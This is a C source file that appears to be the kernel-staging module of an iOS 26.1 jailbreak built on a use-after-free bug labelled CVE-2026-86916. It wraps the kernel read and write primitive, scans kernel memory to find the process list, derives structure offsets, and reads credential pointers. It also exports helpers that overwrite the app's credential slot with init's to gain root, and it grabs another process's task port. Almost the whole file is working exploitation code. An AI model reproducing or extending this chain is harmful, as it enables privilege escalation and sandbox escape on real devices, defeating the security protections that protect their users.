// jb_stage.c — v4: CVE-2026-86916 bring-up for 23B85.
//
// v3 died on a fact, not a bug: the 26.1 kernelcache is STRIPPED
// (LC_SYMTAB Num Syms 0, no __CTF) — _allproc/_kernel_task are
// unobtainable by any symbol route. v4 therefore finds allproc by
// SCANNING kernel __DATA with the LIST invariant, and derives every
// struct offset from our own live proc with content validation.
//
// OFFSET POLICY (three classes, no guessing):
//   1. SOURCE-CERTAIN  — C layout guarantees (union at 0, packed
//      field order xnu-12377.41.6). Constants, never scanned.
//   2. DUMP-CERTIFIED  — from OUR 23B85 kernelcache (SHA256
//      0dc182a5...fa084): kbase, __DATA scan ranges. Magic-gated at
//      runtime: read must land on MH_MAGIC_64 or the stage refuses.
//   3. RUNTIME-DERIVED — p_pid/p_proc_ro/p_comm located in our live
//      proc, cross-validated (exactly-once pid counts, uid block of
//      the named nodes, launchd comm on pid 1). Ambiguity = refusal:
//      a wrong offset can never become a wrong write.
//
// WRITE SAFETY: one deliberate pre-gate out-of-window read (the kbase
// magic), then the gate opens; EVERY write is read-back verified.
// No p_flag patching anywhere in this file (v3's tfp flag dance was
// removed: host port now comes from jb_stage_host_port(), called as
// ROOT after the cred swap, with zero integer patching).
//
// RUN ORDER (main.m): jb_stage_kernel -> jb_root -> jb_stage_host_port
// -> jb_ram_only. On success the UAF primitive stays ARMED (gate=1)
// for the root plans; every failure closes it and clears the gate.
#include <mach/mach.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include "jb_proto.h"

// ---- class 2: DUMP-CERTIFIED (own 23B85 kernelcache, how-obtained) ---
// Source file: fw/23B85__iPhone12,1/kernelcache.release.iPhone12,1
//   (IPSW iPhone12,1_26.1_23B85, LZFSE-dec via tools/ipsw.exe;
//    macho walk: node script over LC_* commands)
// Facts parsed from the dump:
//   LC_FILESET_ENTRY (cmd 0x80000035) "com.apple.kernel":
//     vmaddr 0xfffffff00700c000 fileoff 0x8000  -> kernel header VA
//   MH magic 0xfeedfacf, filetype 12 (MH_FILESET), ncmds 251
//   __DATA.__data   va 0xfffffff00a9a0000 sz 0x17cf9 -> end ...b7cf9
//   __DATA.__common va 0xfffffff00a9c4000 sz 0x58a58 -> end ...1ca58
//   __DATA.__bss    va 0xfffffff00aa1d000 sz 0x30f00 -> end ...4df00
// Runtime VA = unslid + jb_uaf_slide() (slide is a uniform delta).
// The magic gate below REFUSES unless kbase+slide really holds
// MH_MAGIC_64 — a wrong slide can never become a wrong read chain.
#define JB_KBASE_UNSLID  0xfffffff00700c000ULL
#define JB_MH_MAGIC_64   0xFEEDFACFu
#define JB_SLIDE_ALIGN   0x3FFFu          // >= 16KB page granule

// scan ranges, UNSLID, 8-aligned ends (rounded down from sz)
static const struct { uint64_t lo, hi; } k_scan[3] = {
    { 0xfffffff00a9a0000ULL, 0xfffffff00a9b7cf8ULL },  // __data
    { 0xfffffff00a9c4000ULL, 0xfffffff00aa1ca58ULL },  // __common
    { 0xfffffff00aa1d000ULL, 0xfffffff00aa4df00ULL },  // __bss
};

// ---- class 1: SOURCE-CERTAIN (xnu-12377.41.6) -----------------------
// struct proc: union { LIST_ENTRY p_list; smr_node } is the FIRST
// member -> p_list at 0, le_next at 0, le_prev at 8. LIST semantics:
// node[i+1].le_prev == &node[i].le_next == node[i] (le_next is at
// offset 0, so field address == struct address).
#define OFF_PROC_P_LIST      0u
#define OFF_PROC_P_LIST_PREV 8u
// proc_ro: pr_proc(8) pr_task(8) p_uniqueid(8) idversion(4)
// orig_ppid(4) ppidver(4) csflags(4) = 40 -> p_ucred at 40
#define OFF_PROC_RO_P_UCRED  40u
// proc head: p_list(16) p_pptr(8) p_proc_ro(8) = 32, then packed
// p_ppid(4) p_pgrpid(4) -> p_uid at 40, p_gid at 44 (mobile app = 501)
#define OFF_PROC_P_UID       40u
#define OFF_PROC_P_GID       44u
// p_pid = 80 + sizeof(lck_mtx_t) after p_puniqueid@72/p_mlock@80;
// sizeof(lck_mtx_t) is NOT in public headers -> preference WINDOW
// [80,112) covers every plausible mutex size; outside the window a
// validating offset is taken only if it is the ONLY one.
#define PID_PREF_LO          80u
#define PID_PREF_HI         112u

// ---- class 3: FILL (NONE left in the happy path) ---------------------
// v3's g_allproc/g_off_proc_p_flags/g_mask_proc_tfp_ok FILLs are gone:
// allproc is FOUND below, p_flag is never touched, task_for_pid needs
// no flag patch (runs as root post-swap; device probe confirms).
// Plan C's integer FILLs live in jb_root.c only.

// ---- derived at runtime (populated by find/derive, never guessed) ----
static uint32_t g_off_proc_p_proc_ro;   // proc -> p_proc_ro (back-ptr)
static uint32_t g_off_proc_p_pid;       // proc -> p_pid (content-proof)
static uint32_t g_off_proc_p_comm;      // proc -> p_comm (launchd-proof)

// runtime (slid) state
static uint64_t g_allproc_rt;           // &allproc in kernel memory
static uint64_t g_win_base, g_win_len;  // UAF object window
static int      g_gate;                 // 0: windowed only; 1: raw tier

// ---- FILL: UAF trigger (external, from CVE-2026-86916 PoC) ----------
extern int      jb_uaf_open(void);
extern void     jb_uaf_close(void);
extern int      jb_uaf_window(uint64_t *base, uint64_t *len);
extern int      jb_uaf_kread(uint64_t addr, void *buf, size_t len);
extern int      jb_uaf_kwrite(uint64_t addr, const void *buf, size_t len);
extern uint64_t jb_uaf_slide(void);     // PoC's KASLR leak (delta)

// ---- window + gate ---------------------------------------------------
// heap pattern: bits[63:40] == 0xfffffe — XNU zone/kalloc objects
// live at 0xfffffe00_00000000..0xfffffeff_ffff_ffff (evidence: task
// ptr 0xfffffe198005da88 in a real 23B85 panic log). Image pointers
// (0xfffffff0...) and unmapped garbage fail this filter BEFORE any
// out-of-window read is attempted — the scan can only ever deref
// addresses that look like real kernel heap.
#define JB_IS_HEAP(s) (((s) >> 40) == 0xFFFFFEULL)

static void jb_window_set(uint64_t base, uint64_t len)
{
    g_win_base = base;
    g_win_len  = len;
}

static int win_ok(uint64_t a, size_t n)
{
    if (g_gate) return 1;
    if (!g_win_len || !n) return 0;
    return a >= g_win_base && (a - g_win_base) <= g_win_len - n;
}

// every stage failure funnels here: primitive closed, gate closed —
// a failed stage can never leave a half-armed kernel primitive behind
static int stage_fail(int code)
{
    jb_uaf_close();
    g_gate = 0;
    return code;
}

int kread(uint64_t addr, void *buf, size_t len)
{
    if (!addr || !buf || !len || len > (1u << 20)) return -30;
    if (!win_ok(addr, len)) return -31;    // outside the UAF object
    return jb_uaf_kread(addr, buf, len);
}

int kwrite(uint64_t addr, const void *buf, size_t len)
{
    if (!addr || !buf || !len || len > 4096u) return -32;
    if (!win_ok(addr, len)) return -31;
    if (jb_uaf_kwrite(addr, buf, len)) return -33;

    // read-back: the ONLY thing that makes a write "done"
    void *back = jb_alloc(len);
    if (!back) return -34;
    int rc = -35;
    if (!jb_uaf_kread(addr, back, len) && memcmp(back, buf, len) == 0)
        rc = 0;
    jb_free(back, len);
    return rc;
}

int raw_kread(uint64_t addr, void *buf, size_t len)
{
    if (!g_gate) return -36;               // primitive not proven yet
    if (!addr || !buf || !len || len > (1u << 20)) return -30;
    return jb_uaf_kread(addr, buf, len);
}

int raw_kwrite(uint64_t addr, const void *buf, size_t len)
{
    if (!g_gate) return -36;
    return kwrite(addr, buf, len);         // gate open: window skipped,
}                                           // read-back still enforced

// ---- allproc discovery (v4 core) -------------------------------------
// LIST_HEAD at address A: first node's le_prev == A. EVERY real list
// head satisfies that, so candidates = list heads; content validation
// then separates allproc: at exactly ONE offset our pid occurs once
// AND pid 1 occurs once across the whole list, and the two named
// nodes carry the right uid block (us = 501/501, pid 1 = 0/0).
// No candidate / two candidates = refusal, never a coin flip.
#define JB_WIN_LEN     192u    // proc head window: uid block + pid zone
#define JB_WALK_MAX    8192u   // hard node bound: corrupt = refusal
#define JB_SCAN_CHUNK  4096u   // __DATA chunk size for the slot scan

typedef struct {
    uint32_t count_m[JB_WIN_LEN / 4];  // dword == mypid, per offset
    uint32_t count_1[JB_WIN_LEN / 4];  // dword == 1,    per offset
    uint64_t addr_m[JB_WIN_LEN / 4];   // first node carrying mypid
    uint64_t addr_1[JB_WIN_LEN / 4];   // first node carrying 1
} pid_scan_t;

// walk one candidate list and try to prove it is allproc.
// returns 0 = validated (outs set); -48 read fail (fatal);
// -49 corrupt chain; -50 no exactly-once offset; -51 over the bound;
// -52 ambiguous offsets; -53 uid-block content check failed.
static int probe_proc_list(uint64_t headA, uint64_t first, int mypid,
                           uint32_t *pid_off_out, uint64_t *me_out,
                           uint64_t *pid1_out)
{
    pid_scan_t sc;
    memset(&sc, 0, sizeof sc);

    uint64_t prev = headA;                 // first node's le_prev = head
    uint64_t p    = first;
    int ended = 0;

    for (uint32_t i = 0; i < JB_WALK_MAX; i++) {
        uint8_t win[JB_WIN_LEN];
        if (raw_kread(p, win, sizeof win)) return -48;

        // le_prev must chain back to where we came from. A mismatch
        // means the list was mutated mid-walk or the candidate was
        // never a list — either way: refuse, never trust partials.
        uint64_t lp = jb_pac_strip(
            *(const uint64_t *)(const void *)(win + OFF_PROC_P_LIST_PREV));
        if (lp != prev) return -49;

        for (uint32_t o = 0; o + 4 <= JB_WIN_LEN; o += 4) {
            uint32_t v;
            memcpy(&v, win + o, 4);
            if ((int)v == mypid) {
                if (!sc.count_m[o / 4]) sc.addr_m[o / 4] = p;
                sc.count_m[o / 4]++;
            } else if (v == 1) {
                if (!sc.count_1[o / 4]) sc.addr_1[o / 4] = p;
                sc.count_1[o / 4]++;
            }
        }

        uint64_t next = jb_pac_strip(
            *(const uint64_t *)(const void *)(win + OFF_PROC_P_LIST));
        if (!next) { ended = 1; break; }   // clean end of list
        if (!JB_IS_HEAP(next) || next == p) return -49;
        prev = p;
        p    = next;
        // i == MAX-1 with a live next: the walk ran out of bound
        // before seeing the list end — counts would be incomplete
        if (i == JB_WALK_MAX - 1) return -51;
    }
    if (!ended) return -51;

    // pick the offset: prefer the source-plausible pid zone [80,112).
    uint32_t pref_off = 0, oth_off = 0;
    int pref_n = 0, oth_n = 0;
    for (uint32_t w = 0; w < JB_WIN_LEN / 4; w++) {
        if (sc.count_m[w] != 1 || sc.count_1[w] != 1) continue;
        uint32_t off = w * 4;
        if (off >= PID_PREF_LO && off < PID_PREF_HI) {
            pref_n++; pref_off = off;
        } else {
            oth_n++; oth_off = off;
        }
    }
    uint32_t off;
    if (pref_n == 1)            off = pref_off;   // zone wins over any
    else if (pref_n == 0 && oth_n == 1) off = oth_off; // outside hit
    else if (pref_n == 0 && oth_n == 0) return -50;
    else return -52;                              // ambiguous: refuse

    uint64_t me   = sc.addr_m[off / 4];
    uint64_t pid1 = sc.addr_1[off / 4];
    if (!me || !pid1 || me == pid1) return -50;

    // content proof on BOTH named nodes: this kills every remaining
    // false positive (a random list can satisfy the pid counts, it
    // cannot satisfy our uid AND launchd's root uid at p_uid/p_gid)
    uint8_t w2[JB_WIN_LEN];
    uint32_t uid, gid;
    if (raw_kread(me, w2, sizeof w2)) return -48;
    memcpy(&uid, w2 + OFF_PROC_P_UID, 4);
    memcpy(&gid, w2 + OFF_PROC_P_GID, 4);
    if (uid != 501 || gid != 501) return -53;
    if (raw_kread(pid1, w2, sizeof w2)) return -48;
    memcpy(&uid, w2 + OFF_PROC_P_UID, 4);
    memcpy(&gid, w2 + OFF_PROC_P_GID, 4);
    if (uid != 0 || gid != 0) return -53;

    *pid_off_out = off;
    *me_out      = me;
    *pid1_out    = pid1;
    return 0;
}

// chunked scan of the three dump-certified __DATA ranges. A slot is a
// candidate list head when its value is a heap pointer whose first
// node's le_prev points back at the slot itself. Candidates are
// validated IN PLACE; a SECOND validation aborts with -45 (two lists
// claim to be allproc — trust nothing, pick nothing).
static int find_allproc(int mypid, uint64_t slide,
                        uint64_t *head_out, uint32_t *pid_off_out,
                        uint64_t *me_out, uint64_t *pid1_out)
{
    uint8_t *chunk = jb_alloc(JB_SCAN_CHUNK);
    if (!chunk) return -34;

    int found = 0, rc = -44;                // default: not found
    for (int r = 0; r < 3 && rc != -45; r++) {
        uint64_t lo = k_scan[r].lo + slide;
        uint64_t hi = k_scan[r].hi + slide;
        for (uint64_t a = lo; a < hi; ) {
            uint64_t rem = hi - a;
            uint32_t n = (uint32_t)(rem < JB_SCAN_CHUNK ? rem
                                                        : JB_SCAN_CHUNK);
            if (raw_kread(a, chunk, n)) { rc = -47; goto out; }

            for (uint32_t o = 0; o + 8 <= n; o += 8) {
                uint64_t v;
                memcpy(&v, chunk + o, 8);
                uint64_t s = jb_pac_strip(v);
                if (!JB_IS_HEAP(s) || (s & 7)) continue;

                // list-head invariant: first node's le_prev == &head.
                // This one 8-byte read rejects every non-list pointer
                // in __DATA before any walk is attempted.
                uint64_t A = a + o;
                uint64_t lp = 0;
                if (raw_kread(s + OFF_PROC_P_LIST_PREV, &lp, 8)) {
                    rc = -47; goto out;
                }
                if (jb_pac_strip(lp) != A) continue;

                uint32_t po = 0;
                uint64_t me = 0, pid1 = 0;
                int trc = probe_proc_list(A, s, mypid, &po, &me, &pid1);
                if (trc == 0) {
                    if (found) { rc = -45; goto out; }  // ambiguous
                    found = 1;
                    *head_out    = A;
                    *pid_off_out = po;
                    *me_out      = me;
                    *pid1_out    = pid1;
                    rc = 0;                             // keep scanning
                } else if (trc == -48) {
                    rc = -48; goto out;                 // primitive broke
                } else {
                    // expected rejections (-49/-50/-51/-52/-53) log
                    // once per candidate: enough signal to debug the
                    // layout, not enough to drown stderr
                    jb_log("stage: list 0x%llx rejected: %d",
                           (unsigned long long)A, trc);
                }
            }
            a += n;
        }
    }
out:
    jb_free(chunk, JB_SCAN_CHUNK);
    return rc;
}

// ---- offset derivation (rest) ----------------------------------------
// p_proc_ro: 8-aligned heap pointer in our proc head whose target's
// first qword points BACK at us (pr_proc). The back-pointer must name
// the exact object we read it from — a coincidence cannot survive it.
// p_comm: our own name in our proc head, proven on pid 1 = "launchd".
static int derive_rest(const char *myname, uint64_t me, uint64_t pid1)
{
    if (!myname || !*myname) return -60;

    uint8_t win[JB_WIN_LEN];
    if (raw_kread(me, win, sizeof win)) return -55;
    int found = -1;
    for (uint32_t o = 8; o + 8 <= JB_WIN_LEN; o += 8) {
        uint64_t v = jb_pac_strip(*(const uint64_t *)(const void *)(win + o));
        if (!JB_IS_HEAP(v)) continue;
        uint64_t back = 0;
        if (raw_kread(v, &back, 8)) return -55;
        if (jb_pac_strip(back) == me) {
            if (found >= 0) return -56;    // ambiguous: refuse
            found = (int)o;
        }
    }
    if (found < 0) return -57;
    g_off_proc_p_proc_ro = (uint32_t)found;

    // p_comm: 2KB covers p_list..p_sigacts..p_comm (source walk puts
    // p_comm ≈1.1-1.3KB in); one window, our name exactly once
    uint8_t big[2048];
    if (raw_kread(me, big, sizeof big)) return -58;
    size_t nlen = strlen(myname);
    if (nlen + 1 > sizeof big) return -60;
    int coff = -1;
    for (size_t o = 0; o + nlen + 1 <= sizeof big; o++) {
        if (memcmp(big + o, myname, nlen) == 0 && big[o + nlen] == 0) {
            if (coff >= 0) return -59;     // name twice: refuse
            coff = (int)o;
        }
    }
    if (coff < 0) return -60;

    char nm[17];
    memset(nm, 0, sizeof nm);
    if (raw_kread(pid1 + (uint32_t)coff, nm, 17)) return -61;
    if (strcmp(nm, "launchd") != 0) return -62;   // not the comm field
    g_off_proc_p_comm = (uint32_t)coff;
    return 0;
}

// ---- stage -----------------------------------------------------------
int jb_stage_kernel(struct jb_ctx *c)
{
    if (!c) return -39;
    memset(c, 0, sizeof *c);

    // 1. fire the UAF, clamp the window to the object (window must at
    //    least hold the 16B self-test below)
    if (jb_uaf_open()) return -41;
    uint64_t wb = 0, wl = 0;
    if (jb_uaf_window(&wb, &wl) || !wb || wl < 16)
        return stage_fail(-42);
    jb_window_set(wb, wl);

    // 2. KASLR + the ONE deliberate pre-gate out-of-window read:
    //    4 bytes at kbase+slide must be MH_MAGIC_64. Bad slide or bad
    //    dump constants die HERE, before anything else is read.
    uint64_t slide = jb_uaf_slide();
    if ((slide & JB_SLIDE_ALIGN) != 0) return stage_fail(-86);
    uint64_t kbase = JB_KBASE_UNSLID + slide;
    if (!jb_is_kptr(kbase)) return stage_fail(-86);
    uint32_t magic = 0;
    if (jb_uaf_kread(kbase, &magic, 4) || magic != JB_MH_MAGIC_64)
        return stage_fail(-43);
    g_gate = 1;                           // primitive proven: raw tier

    // 3. write self-test, IN-WINDOW: read 16 bytes of the UAF object,
    //    write the very same bytes back, read back and compare.
    //    Proves the write path before any downstream code depends on
    //    it, and touches nothing but our own object's existing bytes.
    uint8_t t0[16], t1[16];
    if (jb_uaf_kread(g_win_base, t0, sizeof t0) ||
        kwrite(g_win_base, t0, sizeof t0) ||
        jb_uaf_kread(g_win_base, t1, sizeof t1) ||
        memcmp(t0, t1, sizeof t0))
        return stage_fail(-77);

    // 4. find allproc + p_pid + our proc + pid 1's proc (scan core)
    uint64_t me = 0, pid1 = 0;
    uint32_t pid_off = 0;
    int rc = find_allproc((int)getpid(), slide, &g_allproc_rt,
                          &pid_off, &me, &pid1);
    if (rc) return stage_fail(rc);
    g_off_proc_p_pid = pid_off;

    // 5. p_proc_ro + p_comm, each proven against independent evidence
    const char *myname = getprogname();
    rc = derive_rest(myname ? myname : "", me, pid1);
    if (rc) return stage_fail(rc);

    // 6. two-hop cred read: proc -> p_proc_ro -> p_ucred. Content
    //    check: cr_uid at ucred+24 must be 501 (we are still the app)
    //    — this simultaneously proves ro+40 IS the cred slot and that
    //    plan A's +24 layout assumption holds on this kernel.
    uint64_t ro = 0;
    if (raw_kread(me + g_off_proc_p_proc_ro, &ro, 8) ||
        !jb_is_kptr((ro = jb_pac_strip(ro))))
        return stage_fail(-67);
    uint64_t cred = 0;
    if (raw_kread(ro + OFF_PROC_RO_P_UCRED, &cred, 8) ||
        !jb_is_kptr((cred = jb_pac_strip(cred))))
        return stage_fail(-68);
    uint32_t cr_uid = 0;
    if (raw_kread(cred + 24, &cr_uid, 4) || cr_uid != 501)
        return stage_fail(-68);
    c->cred = cred;   // canonical; plan A mutates integers through it,
                      // plan B copies init's RAW slot bytes instead

    // success: primitive STAYS armed (gate=1) for jb_root_*.
    // c->host is deliberately NOT set here — jb_stage_host_port()
    // runs AFTER the cred swap, as root, with no integer patching.
    return 0;
}

// ---- exported accessors ----------------------------------------------
// The two-hop path lives here so the root plans never re-derive it:
// a single-hop read would silently return a mlock dword as a pointer.
uint64_t jb_stage_allproc(void)
{
    return g_allproc_rt;                   // 0 until the stage has run
}

uint64_t jb_stage_proc_ro(uint64_t proc)
{
    if (!proc || !g_off_proc_p_proc_ro) return 0;
    uint64_t ro = 0;
    if (raw_kread(proc + g_off_proc_p_proc_ro, &ro, 8)) return 0;
    ro = jb_pac_strip(ro);
    return JB_IS_HEAP(ro) ? ro : 0;
}

// address of the p_ucred slot inside proc_ro — plan B copies init's
// verbatim (PAC'd) slot bytes into ours THROUGH this address
uint64_t jb_stage_cred_slot(uint64_t proc)
{
    uint64_t ro = jb_stage_proc_ro(proc);
    return ro ? ro + OFF_PROC_RO_P_UCRED : 0;
}

// canonical (stripped) cred pointer — READS only, never written back
int jb_stage_cred_get(uint64_t proc, uint64_t *cred_out)
{
    if (!cred_out) return -63;
    uint64_t slot = jb_stage_cred_slot(proc);
    if (!slot) return -64;
    uint64_t cred = 0;
    if (raw_kread(slot, &cred, 8)) return -65;
    cred = jb_pac_strip(cred);
    if (!JB_IS_HEAP(cred)) return -66;
    *cred_out = cred;
    return 0;
}

// plan B write: `cred` must be the RAW 8 bytes of a slot (init's
// PAC'd signature travels with them). raw_kwrite read-back verifies.
int jb_stage_cred_set(uint64_t proc, uint64_t cred)
{
    if (!proc || !jb_is_kptr(jb_pac_strip(cred))) return -69;
    uint64_t slot = jb_stage_cred_slot(proc);
    if (!slot) return -69;
    return raw_kwrite(slot, &cred, 8);
}

// walk allproc for a pid — needs stage (list head + pid offset)
uint64_t jb_stage_proc_of_pid(int pid)
{
    if (!g_allproc_rt || !g_off_proc_p_pid) return 0;

    uint64_t head = 0;
    if (raw_kread(g_allproc_rt, &head, 8)) return 0;
    uint64_t p = jb_pac_strip(head);
    if (!JB_IS_HEAP(p)) return 0;

    for (int i = 0; p && i < 8192; i++) {
        int pd = -1;
        if (raw_kread(p + g_off_proc_p_pid, &pd, 4)) return 0;
        if (pd == pid) return p;

        uint64_t next = 0;
        if (raw_kread(p + OFF_PROC_P_LIST, &next, 8)) return 0;
        next = jb_pac_strip(next);
        if (next == p) return 0;           // self-loop: corrupt, stop
        p = next;
    }
    return 0;
}

// name lookup via the DERIVED p_comm offset (validated twice: our own
// name matched, "launchd" matched on pid 1)
static int proc_pid_by_name(const char *want, int *pid_out)
{
    if (!g_allproc_rt || !g_off_proc_p_comm || !g_off_proc_p_pid)
        return -70;

    uint64_t head = 0;
    if (raw_kread(g_allproc_rt, &head, 8)) return -71;
    uint64_t p = jb_pac_strip(head);
    if (!JB_IS_HEAP(p)) return -71;

    for (int i = 0; p && i < 8192; i++) {
        char comm[32];
        memset(comm, 0, sizeof comm);
        if (raw_kread(p + g_off_proc_p_comm, comm, 17)) return -72;
        if (strcmp(comm, want) == 0) {
            int pd = -1;
            if (raw_kread(p + g_off_proc_p_pid, &pd, 4)) return -73;
            *pid_out = pd;
            return 0;
        }
        uint64_t next = 0;
        if (raw_kread(p + OFF_PROC_P_LIST, &next, 8)) return -74;
        next = jb_pac_strip(next);
        if (next == p) return -75;
        p = next;
    }
    return -76;
}

// ---- host task port (run AFTER jb_root, as root) ---------------------
// v3 patched p_flag around task_for_pid — removed: p_flag's offset is
// not derivable without debug info, and patching an unverified dword
// is exactly the class of write this project forbids. As root the
// uid gate (suser()) passes; iOS 26 reportedly dropped the entitlement
// check (burrejak22), so plain task_for_pid is expected to succeed.
// Device probe: EPERM here -> diagnose sandbox/AMFI, don't patch.
int jb_stage_host_port(task_t *out)
{
    if (!out) return -39;
    if (!g_gate || !g_off_proc_p_comm || !g_off_proc_p_pid) return -79;

    static const char *kHosts[] = { "backboardd", "runningboardd", NULL };
    int host_pid = 0, found = 0;
    for (int i = 0; kHosts[i]; i++)
        if (proc_pid_by_name(kHosts[i], &host_pid) == 0) {
            found = 1;
            break;
        }
    if (!found) return -80;

    task_t h = MACH_PORT_NULL;
    kern_return_t kr = task_for_pid(mach_task_self(), host_pid, &h);
    if (kr != KERN_SUCCESS) {
        jb_log("stage: task_for_pid(%s,%d) kr=%d", kHosts[0], host_pid, kr);
        return -82;
    }
    if (!h) return -81;

    int got = 0;
    if (pid_for_task(h, &got) != KERN_SUCCESS || got != host_pid) {
        mach_port_deallocate(mach_task_self(), h);
        return -83;
    }
    *out = h;
    return 0;
}
